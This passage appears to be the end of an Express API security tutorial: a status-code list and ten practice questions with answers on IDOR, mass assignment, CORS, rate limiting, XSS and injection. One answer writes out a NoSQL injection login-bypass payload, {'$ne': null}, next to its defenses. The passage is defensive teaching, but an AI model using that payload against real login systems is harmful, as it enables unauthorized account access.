| Supply chain         | Lockfile, `npm audit`, Dependabot                 |

Status codes: 400 invalid input, 401 not authenticated, 403 forbidden, 404 not found or hidden, 409 conflict, 429 rate limited.

---

## Practice Questions

1. What is the difference between 401 and 403?

<details><summary>Answer</summary>

401 means the request lacks valid authentication (the server does not know who you are). 403 means you are authenticated but not permitted to perform the action.
</details>

2. What is IDOR and what is the most robust fix in a database query?

<details><summary>Answer</summary>

Insecure Direct Object Reference (Broken Object Level Authorization): accessing another user's object by changing an id. Include the owner or tenant in the query itself (`findOne({ _id, userId })`), returning 404 when nothing matches.
</details>

3. Why is `Model.create(req.body)` dangerous?

<details><summary>Answer</summary>

Mass assignment: clients can set fields they should not control, such as `role`, `isAdmin`, or `ownerId`. Whitelist fields or use a strict schema, and take ownership from the session.
</details>

4. When would you choose ABAC over RBAC?

<details><summary>Answer</summary>

When decisions depend on attributes and context beyond a role, such as resource status, ownership, department, tenant, or time of day. RBAC alone cannot express "editors can publish only posts in review."
</details>

5. Does CORS protect your API from unauthorized clients?

<details><summary>Answer</summary>

No. CORS is enforced only by browsers and controls which origins' scripts can read responses. curl, servers, and attackers' scripts outside browsers ignore it, so authentication and authorization are still required.
</details>

6. Why is `cors({ origin: true, credentials: true })` (reflecting any origin) a vulnerability?

<details><summary>Answer</summary>

Any malicious site could make credentialed requests from a victim's browser and read the responses. Use an explicit allowlist of exact origins.
</details>

7. Why must a rate limiter use a shared store in multi-instance deployments, and what must you configure behind a proxy?

<details><summary>Answer</summary>

In-memory counters are per process, so an attacker's budget multiplies by the number of instances; use Redis. Behind a proxy set `trust proxy` correctly so the client's real IP, not the proxy's, is the key.
</details>

8. Show how a NoSQL injection login bypass works and one way to stop it.

<details><summary>Answer</summary>

Sending `{"password": {"$ne": null}}` makes the filter match any password. Stop it by validating that credentials are strings (Zod or `String()`), stripping `$` keys, and verifying passwords by hash comparison instead of in the query.
</details>

9. What is the main defense against XSS, and what are the supporting layers?

<details><summary>Answer</summary>

Context-aware output encoding (auto-escaping templates, `textContent`). Supporting layers: sanitizing allowed HTML with an allowlist library, a strict Content Security Policy, and `HttpOnly` cookies to limit damage.
</details>

10. Map "A01 Broken Access Control" and "A03 Injection" to concrete Express controls.

<details><summary>Answer</summary>

A01: deny-by-default auth middleware, RBAC/ABAC checks, ownership filters in queries, no mass assignment, strict CORS. A03: parameterized SQL, schema validation, operator stripping for Mongo, `execFile` instead of `exec`, output encoding and CSP against XSS.
</details>
